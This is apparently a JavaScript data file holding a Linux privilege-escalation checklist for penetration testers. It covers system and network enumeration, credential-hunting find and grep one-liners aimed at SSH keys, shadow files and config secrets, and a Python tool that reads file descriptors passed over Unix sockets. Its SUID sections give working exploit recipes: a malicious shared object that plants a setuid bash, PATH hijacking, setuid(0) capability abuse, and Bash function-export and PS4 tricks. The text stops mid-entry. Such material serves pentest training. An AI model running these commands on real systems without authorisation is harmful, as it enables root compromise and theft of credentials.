checklist["linux_privesc"] = [
    {
        chapter: "1. Situational awareness & strategy",
        checks: [
            {
                title: "Initial awareness",
                description: "Initial awareness about who you are",
                code: `# 1. identify who you are
id
whoami
hostname

# 2. Check your sudo privileges
sudo -l
# If you currently dont have a password and want to see if you can run sudo to decide if you want to hunt for the users pass
# If you get info, then you can run sudo otherwise it will show you that your current user cant run sudo
sudo -v

# 3. list other users on the system
cat /etc/passwd

# 4. view the groups of other users above >= 1000
for user in $(cat /etc/passwd | awk -F: '$3 >= 1000 {print $1}'); do echo "### Groups for $user ###"; groups $user; done
`,
                code_language: bash,
            },
            {
                title: "Network information",
                description: "Gather information about the NIC, routes, and ARP table.",
                code: `# 1. Networking information - check your IP-addresses
# 1A. List network interfaces (check for multiple network adapters)
ifconfig
ip a
ipa

# 1B. View known routes
ip route
route

# 1C. View the ARP table (other hosts inside the network)
ip neigh

# 2. view listening ports and services
netstat -ntlp
ss -tulpen

# 3. show firewall rules (if iptables is used)
cat /etc/iptables/rules.v4`,
                code_language: bash,
            },
            {
                title: "Kernel & OS Information",
                description: "Gather information about the Kernel & OS Information",
                code: `# 1. Display kernel and version information
uname -a

# 2. Display detailed kernel version
cat /proc/version

# 3. Display the OS release information
cat /etc/os-release

# 4. Display CPU architecture details
lscpu`,
                code_language: bash,
            },
            {
                title: "Process enumeration",
                description: "Enumerate processes using ps or pspy32",
                code: `# 1. Check processes running as root
ps aux | grep "^root"

# 2. List running processes in a tree structure
ps -ef --forest

# 3. Monitor processes in real-time (great for catching cron jobs)
watch -n 1 "ps aux | grep root"

# 4. Use pspy to monitor processes without root permissions
./pspy32

#####
# If you see any root/uid 0 processes running; take note of the files being executed. Are the files writeable to you? Are their any factors the script or process is running you can overwrite or modify?

# Make sure you read the contents of the scripts running and look at their permissions to determine if anything abusable is present. For example if the script does cd /some/directory/you/can/write and uses ./ convention thus meaning that you can potentially replace a file or create a file within that directory that the script is executing an element from
#####
`,
                code_language: bash,
            },
            {
                title: "Essential enumeration scripts",
                description: "Important enumeration script that can lead to local privilege escalation",
                code: `# Automated enumeration tools
# 1. linpeas                
./linpeas_fat.sh -e

# 2. linenum
./LinEnum.sh

# 3. linux-exploit-suggester
./linux-exploit-suggester-2.pl

# 4. Linux Smart Enumeration
./lse.sh -l2

# 5. pspy
./pspy32
./pspy64

# run a script, output to file for later review
./script | tee output.txt
`,
                code_language: bash,
            },
            {
                title: "Advanced Process Monitoring",
                description: "",
                code: `# 1. Pipe pspy output to filter for interesting events
./pspy64 | grep -E "(uid=0|root|admin|shadow|cron)"

# 2. Monitor file modifications in real-time
inotifywait -m -r /etc /var/www /opt 2>/dev/null

# 3. Check if any processes are connecting to unexpected ports
watch -n 1 "netstat -tulpn | grep LISTEN"`,
                code_language: bash,
            },
        ]
    },
    {
        chapter: "2. Password Mining & Credentials Hunting",
        checks: [
            {
                title: "Search for sensitive filenames, keywords and extensions",
                description: "Search for sensitive files",
                code: `# 1. search for credentials, starting from the current directory - print if a .git dir is found
find ./ -type d -name .git 2>/dev/null -printf '.git directory found in "%h"\\\\n'; grep -rEniI --color=always --exclude-dir={.git,node_modules,vendor,dist,build,.venv,venv,__pycache__,.idea} --exclude={'*.min.js','*.map','*.lock','*.svg'} '(password|passwd|pwd|passphrase|db_(host|name|user|pass|port)|conn(ection)?(_?string)?|secret[_-]?access[_-]?key|access[_-]?key([_-]?id)?|api[_-]?key|app[_-]?key|secret[_-]?key|encryption[_-]?key|signing[_-]?(secret|key)|client[_-]?secret|private[_-]?key|auth[_-]?token|access[_-]?token|refresh[_-]?token|bearer|secret|token|credentials?|auth|username|login)([^[:alnum:][:space:]]?[[:space:]]*[:=]|[^[:alnum:][:space:]][[:space:]]*,)|[a-z][a-z0-9+.-]*://[^/[:space:]]+:[^@[:space:]]+@' ./ 2>/dev/null | cut -c1-200

# try from the following directories atleast:
/etc
/var/www

# 2. search for sensitive files
find / \\( -path '/snap' -o -path '/snap/*' -o -path '/usr/bin' -o -path '/usr/bin/*' -o -path '/usr/lib' -o -path '/usr/lib/*' -o -path '/usr/share/ca-certificates' -o -path '/usr/share/ca-certificates/*' -o -path '/etc/ssl' -o -path '/etc/ssl/*' -o -path '/boot' -o -path '/boot/*' \\) -prune -o \\( -type f -o -type l \\) \\( -iname 'id_rsa' -o -iname 'id_dsa' -o -iname 'id_ecdsa' -o -iname 'id_ed25519' -o -iname '*.ppk' -o -iname 'authorized_keys' -o -iname 'known_hosts' -o -iname '*.pem' -o -iname '*.key' -o -iname '*.pfx' -o -iname '*.p12' -o -iname '*.pkcs12' -o -iname '*.jks' -o -iname '*.keystore' -o -iname '*.crt' -o -iname '*.kdbx' -o -iname '*.kdb' -o -iname '*.psafe3' -o -iname '*.agilekeychain' -o -iname '.env' -o -iname '.env.*' -o -iname '*.env' -o -iname 'wp-config.php' -o -iname 'config.php' -o -iname 'settings.py' -o -iname 'local_settings.py' -o -iname 'web.config' -o -iname 'application*.properties' -o -iname 'application*.yml' -o -iname 'secrets*.y*ml' -o -iname 'credentials*.y*ml' -o -iname '.netrc' -o -iname '.pgpass' -o -iname '.my.cnf' -o -iname '.git-credentials' -o -iname '.npmrc' -o -iname '.pypirc' -o -iname '.dockercfg' -o -iname 'config.json' -o -iname 'credentials' -o -iname 'kubeconfig' -o -iname '*.kubeconfig' -o -iname '.boto' -o -iname '*.ovpn' -o -iname '*.rdp' -o -iname '*.tfstate' -o -iname '*.tfstate.backup' -o -iname '*.tfvars' -o -iname 'vault-*' -o -iname '*history' -o -iname '.*_history' -o -iname 'shadow' -o -iname 'passwd' -o -iname '.htpasswd' -o -iname 'htpasswd' -o -iname '*.bak' -o -iname '*.old' -o -iname '*.orig' -o -iname '*.backup' -o -iname '*.sql' -o -iname '*.sqlite' -o -iname '*.sqlite3' -o -iname '*.db' -o -iname '*.dump' \\) -printf '%p\\n' 2>/dev/null
`,
                code_language: "bash",
            },
            {
                title: "File & Directory Enumeration",
                description: "Do a thorough enumeration on most common directories and files to see if any directories or uncommon filesystems are present",
                code: `# 1. Check environment files for credentials & list common directories to see the number of files
printf '\\033[1m===== Files & Directories =====\\033[0m\\n'; { awk -F: '{print $6; print $6"/Documents"; print $6"/Downloads"; print $6"/Desktop"}' /etc/passwd; echo /opt; echo /var/www/html; } | sort -u | while read -r p; do case "$p" in /|/dev|/proc|/run|/run/*|/bin|/sbin|/usr/bin|/usr/sbin|/var/log|/var/log/*|/var/backups|/var/backups/*|/var/lib|/var/lib/*|/nonexistent*) continue;; esac; [ -d "$p" ]||continue; f=$(find "$p" -type f 2>/dev/null|wc -l); d=$(find "$p" -mindepth 1 -type d 2>/dev/null|wc -l); if [ $((f+d)) -gt 0 ]; then printf '\\033[32m[+] %s files and %s directories found on path: %s\\033[0m\\n' "$f" "$d" "$p"; else printf '\\033[31m[-] %s files and %s directories found on path: %s\\033[0m\\n' "$f" "$d" "$p"; fi; done; printf '\\n\\033[1m===== User File Content =====\\033[0m\\n'; awk -F: '{print $6}' /etc/passwd|sort -u|while read -r h; do case "$h" in /|/dev|/proc|/run|/run/*|/bin|/sbin|/usr/bin|/usr/sbin|/var/log|/var/log/*|/var/backups|/var/backups/*|/var/lib|/var/lib/*|/nonexistent*) continue;; esac; for f in .bashrc .profile .bash_history; do [ -s "$h/$f" ]&&[ -r "$h/$f" ]&&printf '\\033[32m[+] %s lines of content in: %s/%s\\033[0m\\n' "$(wc -l <"$h/$f" 2>/dev/null)" "$h" "$f"; done; done

# 2. Look for uncommon filesystems
df -h | grep -v "tmpfs\\|proc\\|sysfs\\|devtmpfs\\|cgroup"`,
                code_language: bash,
            },
            {
                title: "Mail Content",
                description: "Check if you can read content of the mailbox of a user",
                code: `# 1. read out the mail content - with SMTP (port 25) enabled this is a must!
cat /var/mail/$(whoami)
cat /var/spool/mail/$(whoami)`,
                code_language:
                bash,
            },
            {
                title: "view unix sockets | read unix sockets",
                description: "See if there are any sensitive unix sockets",
                code: `#!/usr/bin/env python3
# socket_read.py
#
# Two things in one tool:
#
# 1. DISCOVERY MODE (run with no socket path):
#    Scan the system for Unix domain sockets, work out which ones the current
#    user can read from and which ones can be connected to (written to), print
#    both lists, and let you pick one from a menu to connect to and read.
#
# 2. DIRECT MODE (run with a socket path):
#    Connect straight to that one socket and read from it.
#
# Background in plain language:
#   A Unix socket can do a special trick. Instead of only sending normal bytes,
#   the process on the other end can hand you an *open file descriptor* (FD) —
#   think of it as passing you an already-unlocked door rather than telling you
#   where the door is. This is done through a mechanism called SCM_RIGHTS, and the
#   FD shows up in the "ancillary data" (a.k.a. control message) of a recvmsg()
#   call, not in the normal message body.
#
#   The important security detail: an FD received this way keeps the *sender's*
#   access rights. If a root daemon opened a file and passes you the FD, you can
#   read it even if your own user would normally be denied. That is exactly the
#   kind of privilege-boundary issue worth flagging in a pentest report.
#
#   A note on "readable" vs "writable" sockets: to actually *connect* to a Unix
#   socket you need WRITE permission on the socket file (read permission alone
#   isn't enough). So the "writable / connectable" list is the one you can act on;
#   the "readable" list is shown because it's still useful recon. The permission
#   checks use os.access(), which reflects your real user/group — quick and handy,
#   but note it doesn't fully account for ACLs and is a point-in-time check.
 
import argparse
import fnmatch
import socket
import array
import os
import stat
import sys
 
 
# ---- Default settings ------------------------------------------------------
# These are just the fallback values used when the matching command-line option
# isn't given. See parse_args() at the bottom for how they're exposed.
 
# Where to look for sockets when discovering. You can override with
# --search-path (repeatable). These cover the usual spots daemons put sockets.
DEFAULT_SEARCH_PATHS = ["/run", "/var/run", "/tmp", "/dev", "/var/lib"]
 
# Directories we never want to descend into (huge, virtual, or pointless to
# walk for sockets). Pruned during the filesystem scan.
PRUNE_DIRS = {"/proc", "/sys"}
 
# Glob patterns for the "default" sockets that ship with a normal Linux system:
# systemd, dbus, udev, journald, per-user session buses, and similar plumbing.
# These are hidden by default because on an engagement they're just noise — you
# want the non-standard, application/management sockets. Use --include-default
# to show them too. Note: fnmatch '*' also spans '/', so "/run/systemd/*"
# matches everything under that tree.
DEFAULT_SYSTEM_PATTERNS = [
    "/run/systemd/*",       # systemd private/notify/journal/userdb sockets
    "/run/udev/*",          # udev control
    "/run/dbus/*",          # system dbus bus
    "/var/run/dbus/*",      # same, via the legacy /var/run symlink
    "/run/user/*",          # per-user runtime dir (session bus, etc.)
    "/dev/log",             # classic syslog socket
    "/run/initctl",         # upstart/sysvinit control
    "/run/lvm/*",           # LVM
    "/run/dmeventd-*",      # device-mapper event daemon
    "/run/mdadm/*",         # mdadm monitor
    "/run/rpcbind.sock",    # rpcbind
]
 
# How many FDs we're prepared to receive in a single message. The kernel needs
# a buffer big enough to hold them all; if it's too small, FDs get silently
# dropped. 64 slots is generous for most cases.
DEFAULT_MAX_FDS = 64
 
# How many bytes of the *normal* message body to read per recvmsg() call.
DEFAULT_MSG_BUFSIZE = 4096
 
# How big a chunk to read at a time when pulling data out of a received FD.
DEFAULT_READ_CHUNK = 65536
 
# How long (seconds) to wait on connect/recvmsg before giving up, so a silent
# socket doesn't hang the tool forever.
DEFAULT_TIMEOUT = 3.0
 
 
# Human-readable labels for the socket types we might meet.
SOCK_TYPE_LABELS = {
    socket.SOCK_STREAM: "STREAM",
    socket.SOCK_DGRAM: "DGRAM",
    socket.SOCK_SEQPACKET: "SEQPACKET",
}
 
# Maps the raw hex "Type" field from /proc/net/unix to a socket type constant.
PROC_TYPE_MAP = {
    "0001": socket.SOCK_STREAM,
    "0002": socket.SOCK_DGRAM,
    "0005": socket.SOCK_SEQPACKET,
}
 
 
# ---------------------------------------------------------------------------
# Discovery
# ---------------------------------------------------------------------------
 
def parse_proc_net_unix():
    # Read /proc/net/unix to learn about every bound Unix socket the kernel knows
    # about, including ones living in directories we might not walk.
    #
    # Returns a dict: {socket_path: socket_type_constant}.
    #
    # We skip "abstract" sockets (their names start with '@' and have no real file
    # on disk, so we can't stat or path-connect to them) and unnamed ones.
    result = {}
    try:
        with open("/proc/net/unix") as fh:
            next(fh, None)  # drop the header line
            for line in fh:
                parts = line.split()
                # A line only has a path if it carries all 8 columns; the last
                # column is the path. Fewer columns means an unnamed socket.
                if len(parts) < 8:
                    continue
                type_hex = parts[4]
                path = parts[-1]
                # Only keep real filesystem paths.
                if not path.startswith("/"):
                    continue
                result[path] = PROC_TYPE_MAP.get(type_hex, None)
    except OSError:
        # /proc might not be mounted (or readable); just skip this source.
        pass
    return result
 
 
def walk_for_sockets(search_paths):
    # Walk the given directories and return the set of paths that are actually
    # Unix socket files on disk.
    found = set()
    for root in search_paths:
        # topdown=True lets us prune unwanted directories before descending.
        # onerror swallows permission errors so one locked dir doesn't stop us.
        for dirpath, dirnames, filenames in os.walk(
            root, topdown=True, onerror=lambda e: None, followlinks=False
        ):
            # Prune virtual/huge trees in place.
            dirnames[:] = [
                d for d in dirnames
                if os.path.join(dirpath, d) not in PRUNE_DIRS
            ]
            # Sockets are not directories, so they show up as "files" here.
            for name in filenames:
                full = os.path.join(dirpath, name)
                try:
                    # lstat so we describe the link itself, not its target.
                    mode = os.lstat(full).st_mode
                except OSError:
                    continue
                if stat.S_ISSOCK(mode):
                    found.add(full)
    return found
 
 
def is_default_socket(path):
    # True if \`path\` looks like a standard system socket (systemd/dbus/udev/etc.)
    # that we'd normally want to hide from the results.
    return any(fnmatch.fnmatch(path, pat) for pat in DEFAULT_SYSTEM_PATTERNS)
 
 
def discover_sockets(search_paths):
    # Combine both discovery sources (filesystem walk + /proc/net/unix) and work
    # out read/write access for each socket.
    #
    # Returns a sorted list of dicts, each:
    #     {"path": str, "readable": bool, "writable": bool,
    #      "type": int|None, "default": bool}
 
    # Start from /proc so we get socket *types* for free where available.
    proc_sockets = parse_proc_net_unix()
 
    # Merge in whatever the filesystem walk found (type unknown for those).
    all_paths = dict(proc_sockets)  # path -> type (may be None)
    for path in walk_for_sockets(search_paths):
        all_paths.setdefault(path, None)
 
    sockets = []
    for path, sock_type in sorted(all_paths.items()):
        # os.access checks the *real* uid/gid against the file's permissions.
        readable = os.access(path, os.R_OK)
        writable = os.access(path, os.W_OK)
        sockets.append({
            "path": path,
            "readable": readable,
            "writable": writable,
            "type": sock_type,
            "default": is_default_socket(path),
        })
    return sockets
 
 
def type_label(sock_type):
    # Turn a socket type constant (or None) into a short readable label.
    if sock_type is None:
        return "?"
    return SOCK_TYPE_LABELS.get(sock_type, "?")
 
 
def print_discovery(sockets):
    # Print the readable set, the writable set, and then a single numbered menu of
    # every socket so the user can pick one.
    readable = [s for s in sockets if s["readable"]]
    writable = [s for s in sockets if s["writable"]]
 
    print(f"\\nFound {len(sockets)} Unix socket(s) total.")
 
    print(f"\\n== Readable sockets ({len(readable)}) ==")
    if readable:
        for s in readable:
            print(f"  r  {s['path']}  [{type_label(s['type'])}]")
    else:
        print("  (none)")
 
    print(f"\\\\n== Writable / connectable sockets ({len(writable)}) ==")
    if writable:
        for s in writable:
            print(f"  w  {s['path']}  [{type_label(s['type'])}]")
    else:
        print("  (none)")
 
    # The pick list: everything, with r/w flags shown so you know what you're
    # choosing. Connecting really needs 'w', so those are the actionable ones.
    print("\\n== Pick a socket to connect to and read ==")
    for i, s in enumerate(sockets):
        flags = ("r" if s["readable"] else "-") + ("w" if s["writable"] else "-")
        print(f"  [{i:>3}] {flags}  {s['path']}  [{type_label(s['type'])}]")
 
 
def prompt_choice(sockets):
    # Ask the user to pick a socket by number. Returns the chosen dict, or None if
    # they quit or there's nothing to pick.
    if not sockets:
        print("\\nNo sockets to choose from.")
        return None
 
    while True:
        try:
            raw = input("\\nSelect a socket number to read (or 'q' to quit): ")
        except EOFError:
            return None  # e.g. piped input ran out
 
        raw = raw.strip()
        if raw.lower() in ("q", "quit", "exit"):
            return None
        if not raw.isdigit():
            print("  Please enter a number, or 'q' to quit.")
            continue
 
        idx = int(raw)
        if 0 <= idx < len(sockets):
            return sockets[idx]
        print(f"  Out of range — pick between 0 and {len(sockets) - 1}.")
 
 
# ---------------------------------------------------------------------------
# Receiving / reading
# ---------------------------------------------------------------------------
 
def try_connect(path, timeout, preferred_type=None):
    # Connect to a Unix socket, trying socket types until one works.
    #
    # Some sockets are STREAM, some DGRAM, some SEQPACKET, and you have to use a
    # matching type to connect. If we learned the type from /proc we try that
    # first; otherwise we try the common ones in order.
    #
    # Returns (connected_socket, socket_type). Raises the last OSError if none
    # of the types connect.
    order = []
    if preferred_type is not None:
        order.append(preferred_type)
    for t in (socket.SOCK_STREAM, socket.SOCK_SEQPACKET, socket.SOCK_DGRAM):
        if t not in order:
            order.append(t)
 
    last_err = None
    for sock_type in order:
        sock = socket.socket(socket.AF_UNIX, sock_type)
        sock.settimeout(timeout)
        try:
            sock.connect(path)
            return sock, sock_type
        except OSError as err:
            last_err = err
            sock.close()
    raise last_err
 
 
def receive_fds(sock, max_fds, msg_bufsize):
    # Do one recvmsg() and pull out every file descriptor the server sent.
    #
    # Args:
    #     sock        -> the connected Unix socket to read from.
    #     max_fds     -> how many FDs we've sized the control buffer to hold.
    #     msg_bufsize -> how many bytes of the normal message body to read.
    #
    # Returns a tuple: (message_bytes, list_of_fds).
 
    # array of C ints — this is where we collect the raw FD numbers.
    fds = array.array("i")
 
    # CMSG_SPACE(n) tells us how many bytes of control-buffer we need to hold
    # n bytes of FD data. Each FD is the size of one C int, so we ask for room
    # for max_fds of them.
    control_len = socket.CMSG_SPACE(max_fds * fds.itemsize)
 
    # recvmsg returns four things:
    #   msg      -> the normal message bytes
    #   ancdata  -> the "extra" control messages (this is where FDs live)
    #   flags    -> status flags telling us if anything went wrong
    #   addr     -> sender address (unused for Unix stream sockets)
    msg, ancdata, flags, _addr = sock.recvmsg(msg_bufsize, control_len)
 
    # SAFETY CHECK: MSG_CTRUNC means the control buffer wasn't big enough and
    # the kernel threw away some ancillary data — i.e. we may have lost FDs
    # without any error. Warn loudly so we don't silently miss something.
    if flags & socket.MSG_CTRUNC:
        print(
            "WARNING: ancillary data was truncated — some FDs may have been "
            "lost. Try increasing --max-fds.",
            file=sys.stderr,
        )
 
    # Walk through each control message. Each one has a level, a type, and data.
    for cmsg_level, cmsg_type, cmsg_data in ancdata:
        # We only care about the one that carries file descriptors:
        #   level == SOL_SOCKET and type == SCM_RIGHTS
        if cmsg_level == socket.SOL_SOCKET and cmsg_type == socket.SCM_RIGHTS:
            # The FD data must be a whole number of ints. If the buffer got cut
            # off mid-int, chop the leftover partial bytes so we don't corrupt
            # the array. (This trims down to the largest clean multiple.)
            clean_len = len(cmsg_data) - (len(cmsg_data) % fds.itemsize)
            fds.frombytes(cmsg_data[:clean_len])
 
    return msg, list(fds)
 
 
def read_fd(fd, read_chunk):
    # Read everything from a single received file descriptor and return the bytes.
    #
    # Args:
    #     fd         -> the file descriptor to read from.
    #     read_chunk -> how many bytes to grab per read call.
    #
    # Handles two cases:
    #   - Seekable things (regular files): we use pread, which reads from a given
    #     offset without disturbing the file's own position.
    #   - Non-seekable things (pipes, sockets, FIFOs): pread fails on these, so we
    #     fall back to a plain read.
    chunks = []
    offset = 0
    use_pread = True
 
    while True:
        try:
            if use_pread:
                # Read starting at \`offset\`. Works for regular files.
                data = os.pread(fd, read_chunk, offset)
            else:
                # Sequential read for things that can't seek.
                data = os.read(fd, read_chunk)
        except OSError:
            # The most common failure here is ESPIPE ("illegal seek"): the FD
            # points at something non-seekable like a pipe or socket, so pread
            # can't work. Switch to a plain sequential read and retry once.
            if use_pread:
                use_pread = False
                continue
            # If a plain read also failed, there's nothing more we can do.
            raise
 
        if not data:
            break  # empty read means end of file / end of stream
 
        chunks.append(data)
        offset += len(data)
 
    return b"".join(chunks)
 
 
def connect_and_read(path, args, preferred_type=None):
    # Connect to one socket, receive its message + any passed FDs, and print
    # everything. Always cleans up the socket and FDs.
    #
    # Returns an exit code (0 on success, 1 on failure).
    print(f"\\\\n[*] Connecting to {path} ...")
    try:
        sock, sock_type = try_connect(path, args.timeout, preferred_type)
    except OSError as err:
        print(f"ERROR: could not connect to {path}: {err}", file=sys.stderr)
        return 1
 
    print(f"[*] Connected as {type_label(sock_type)}.")
 
    try:
        try:
            msg, fds = receive_fds(sock, args.max_fds, args.msg_bufsize)
        except socket.timeout:
            print("ERROR: timed out waiting for data (socket sent nothing). "
                  "It may expect a request first, or be idle.",
                  file=sys.stderr)
            return 1
        except OSError as err:
            print(f"ERROR: recvmsg failed: {err}", file=sys.stderr)
            return 1
 
        # Show the normal message body (decoded loosely so odd bytes don't crash).
        print("MSG:", msg.decode("utf-8", errors="replace"))
 
        if not fds:
            print("No file descriptors were received.")
            return 0
 
        print(f"Received {len(fds)} file descriptor(s): {fds}")
 
        # Read and print each FD's contents, then always close it so we don't
        # leak descriptors.
        for fd in fds:
            try:
                contents = read_fd(fd, args.read_chunk)
                print(f"\\\\n--- contents of fd {fd} ({len(contents)} bytes) ---")
                print(contents.decode("utf-8", errors="replace"))
            except OSError as err:
                print(f"ERROR reading fd {fd}: {err}", file=sys.stderr)
            finally:
                # Close whether the read worked or not — an open FD we're done
                # with is just a leak.
                try:
                    os.close(fd)
                except OSError:
                    pass
 
        return 0
 
    finally:
        # Always close the socket, even if something above failed.
        sock.close()
 
 
# ---------------------------------------------------------------------------
# Entry points
# ---------------------------------------------------------------------------
 
def run_discovery(args):
    # Scan the system, show the menu, let the user pick, then read.
    search_paths = args.search_path or DEFAULT_SEARCH_PATHS
    print(f"[*] Scanning for Unix sockets in: {', '.join(search_paths)}")
    print("    (plus everything listed in /proc/net/unix)")
 
    all_sockets = discover_sockets(search_paths)
 
    # By default, drop the standard system sockets so only non-default ones
    # remain. --include-default turns the filter off.
    if args.include_default:
        sockets = all_sockets
        hidden = 0
    else:
        sockets = [s for s in all_sockets if not s["default"]]
        hidden = len(all_sockets) - len(sockets)
 
    if hidden:
        print(f"[*] Hiding {hidden} default system socket(s). "
              "Use --include-default to show them.")
 
    print_discovery(sockets)
 
    if args.list_only:
        return 0  # just enumerate, don't prompt
 
    chosen = prompt_choice(sockets)
    if chosen is None:
        print("Nothing selected. Bye.")
        return 0
 
    if not chosen["writable"]:
        print("\\n[!] Heads up: you don't appear to have write permission on "
              "this socket, so connecting will probably fail.")
 
    return connect_and_read(chosen["path"], args, preferred_type=chosen["type"])
 
 
def main(args):
    # If a socket path was given, go straight to it (direct mode).
    if args.socket_path:
        return connect_and_read(args.socket_path, args)
    # Otherwise, discover + pick (discovery mode).
    return run_discovery(args)
 
 
def parse_args(argv=None):
    # Define and read the command-line options.
    #
    # Give a socket path to connect straight to it, or leave it off to scan the
    # system and pick from a menu.
    parser = argparse.ArgumentParser(
        description="Discover Unix sockets (readable/writable) and read from "
                    "one, including any file descriptors it passes over "
                    "SCM_RIGHTS.",
        epilog="examples:\\n"
               "  # scan the system, then pick a socket from the menu:\\n"
               "  %(prog)s\\n\\n"
               "  # just list sockets, don't prompt:\\n"
               "  %(prog)s --list-only\\n\\n"
               "  # connect straight to one socket:\\n"
               "  %(prog)s /run/paperwork/mgmt.sock\\n\\n"
               "  # scan custom locations with a bigger FD buffer:\\n"
               "  %(prog)s --search-path / --max-fds 128",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
 
    # Optional now: omit it to enter discovery mode.
    parser.add_argument(
        "socket_path",
        nargs="?",
        default=None,
        help="path to a Unix socket to connect to directly. If omitted, the "
             "tool scans the system and lets you pick one.",
    )
 
    parser.add_argument(
        "--search-path",
        action="append",
        metavar="DIR",
        help="directory to scan for sockets (repeatable). "
             f"Default: {' '.join(DEFAULT_SEARCH_PATHS)}",
    )
    parser.add_argument(
        "--include-default",
        action="store_true",
        help="also show standard system sockets (systemd, dbus, udev, etc.). "
             "By default only non-default sockets are listed.",
    )
    parser.add_argument(
        "--list-only",
        action="store_true",
        help="only list discovered sockets; don't prompt or connect.",
    )
    parser.add_argument(
        "--timeout",
        type=float,
        default=DEFAULT_TIMEOUT,
        help="seconds to wait on connect/recv before giving up "
             f"(default: {DEFAULT_TIMEOUT})",
    )
    parser.add_argument(
        "--max-fds",
        type=int,
        default=DEFAULT_MAX_FDS,
        help="how many FDs to size the receive buffer for "
             f"(default: {DEFAULT_MAX_FDS})",
    )
    parser.add_argument(
        "--msg-bufsize",
        type=int,
        default=DEFAULT_MSG_BUFSIZE,
        help="bytes of the normal message body to read per recvmsg "
             f"(default: {DEFAULT_MSG_BUFSIZE})",
    )
    parser.add_argument(
        "--read-chunk",
        type=int,
        default=DEFAULT_READ_CHUNK,
        help="bytes to read per chunk when draining each FD "
             f"(default: {DEFAULT_READ_CHUNK})",
    )
 
    return parser.parse_args(argv)
 
 
if __name__ == "__main__":
    sys.exit(main(parse_args()))
`,
                code_language: "language-python",
            },
        ]
    },
    {
        chapter: "3. SUID/SGID Binary exploitation & getcap",
        checks:
            [
                {
                    title: "Finding SUID/ SGID binaries",
                    description: "List all SUID and SGID binaries on the system",
                    code: `# 1. list all SUID binaries (User execution rights)
find / -perm -4000 -type f -printf '%T+ %p\\n' 2>/dev/null | sort -r

# 2. list all SGID binaries (Group execution rights)
find / -perm -2000 -type f -printf '%T+ %p\\n' 2>/dev/null | sort -r

# 3. find both SUID and SGID binaries - color coded, sort by date
{ find / -type f -perm -4000 -printf '\\033[1;31mSUID:\\033[0m %T+ %p\\n' 2>/dev/null | sort -t' ' -k2 -r; find / -type f -perm -2000 ! -perm -4000 -printf '\\033[1;33mSGID:\\033[0m %T+ %p\\n' 2>/dev/null | sort -t' ' -k2 -r; }

# 4. SUID/SGID binaries that are treated differently
# 4A. doas - allows a user to run a command as another user
# - look for 'doas.conf'
# - reference : https://exploit-notes.hdks.org/exploit/linux/privilege-escalation/doas/
find / -iname doas.conf 2> /dev/null`,
                    code_language: bash,
                },
                {
                    title: "File capabilities exploitation",
                    description: "",
                    code: `# Linux capabilties are a granular way of providing elevated permissions to a file to allow it to do a specific action. For example a capability can allow a file to preform file reads as if they are root(meaning read any file)
# 1. Find binaries with capabilities
getcap -r / 2>/dev/null

# Common dangerous capabilities:
# CAP_SETUID - allows changing of UID
# CAP_DAC_OVERRIDE - bypass file read/write/execute permission checks
# CAP_DAC_READ_SEARCH - bypass file/directory read permission checks
# CAP_SYS_ADMIN - basically root
# CAP_NET_RAW - packet sniffing
# CAP_CHOWN - Change file ownership
# +ep means the file can do anything as root(basically setuid)

# Example exploitation:
# If python has cap_setuid+ep
/usr/bin/python -c 'import os; os.setuid(0); os.system("/bin/bash")'

# If perl has cap_setuid+ep
/usr/bin/perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'

# There are infinite potential avenues and thus its important if you encounter an unfimilar binary to look at the documentation or run -h or google the name of the binary with priv esc`,
                    code_language: bash,
                },
                {
                    title: "Shared object injection",
                    description: "",
                    code: `##### REQUIREMENTS:
# A. SUID binary calls missing shared object (.so) file
# B. Write access to the directory containing the missing .so file
                
# 1A. Find missing shared objects with strace
strace /path/to/suid/binary 2>&1 | grep -i -E "open|access|no such file"

# Alternative: use ltrace to also see library calls
ltrace /path/to/suid/binary 2>&1 | grep -i -E "open|access|dlopen"

# 1B. Create malicious shared object
# --- START --- #
cat > /tmp/evil.c << EOF
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject() {
    system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash && /tmp/rootbash -p");
}
EOF
# --- END --- #
##### COMPILE COMMAND:
gcc -shared -fPIC -o /path/to/missing.so /tmp/evil.c

# Run the SUID binary
/path/to/suid/binary

# Execute with elevated privileges
/tmp/rootbash -p`,
                    code_language: bash,
                },
                {
                    title: "One-liners to Hunt for Vulnerable SUID Binaries",
                    description: "",
                    code: `# 1. Find SUID programs calling system() function
for suid in $(find / -type f -perm -4000 2>/dev/null); do strings $suid | grep -i "system(" && echo "System call found in $suid"; done

# 2. Find SUID programs importing insecure library functions
for suid in $(find / -type f -perm -4000 2>/dev/null); do objdump -T $suid 2>/dev/null | grep -E "system|exec|fork|bash" && echo "Vulnerable import in $suid"; done

# 3. Check for SUID programs with relative path bin calls
for suid in $(find / -type f -perm -4000 2>/dev/null); do strings $suid | grep -E "^[a-zA-Z0-9_-]{1,30}$" | sort -u | xargs which 2>/dev/null | grep -v "^/"; done

# 4. Find custom (non-standard) SUID binaries that might be vulnerable
find / -type f -perm -4000

# Check the strings in SUID binary, espcially if it looks custom and see if its calling other programs or executing files without full path`,
                    code_language: bash,
                },
                {
                    title: "Environment Variable Exploitation",
                    description: "",
                    code: `##### REQUIREMENTS:
# A. SUID binary makes relative calls to other programs
# B. Control over PATH environment variable

# 1A. Check for binary calls using strings
strings /usr/local/bin/suid-binary

# 1B. Determine if binary uses system() or execve() with relative paths
strace -v -f -e execve /usr/local/bin/suid-binary 2>&1 | grep exec

# 1C. Alternative: use ltrace to track library calls
ltrace /usr/local/bin/suid-binary 2>&1 | grep -E "system|exec|popen"

# 1D. Modify PATH to include our malicious directory
export PATH=/tmp:$PATH

# 1E. Create malicious binary matching the relative call name
cat > /tmp/program_name << EOF
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
chmod +x /tmp/program_name

# 1F. Execute the SUID binary
/usr/local/bin/suid-binary

# 1G. Run with elevated privileges
/tmp/rootbash -p`,
                    code_language: bash,
                },
                {
                    title: "Abusing Shell Features (Bash < 4.2-048) & Bash debugging mode",
                    description: "",
                    code: `# 1. Verify bash version is vulnerable
bash --version

# 2. Create a bash function with absolute path
function /usr/sbin/service { /bin/bash -p; }

# 3. Export the function
export -f /usr/sbin/service

# 4. Execute the SUID binary
/usr/local/bin/suid-binary

##### BASH DEBUGGING MODE #####

# For binaries that use system() or similar and run via bash
env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash)' /usr/local/bin/suid-binary

# Execute the rootbash
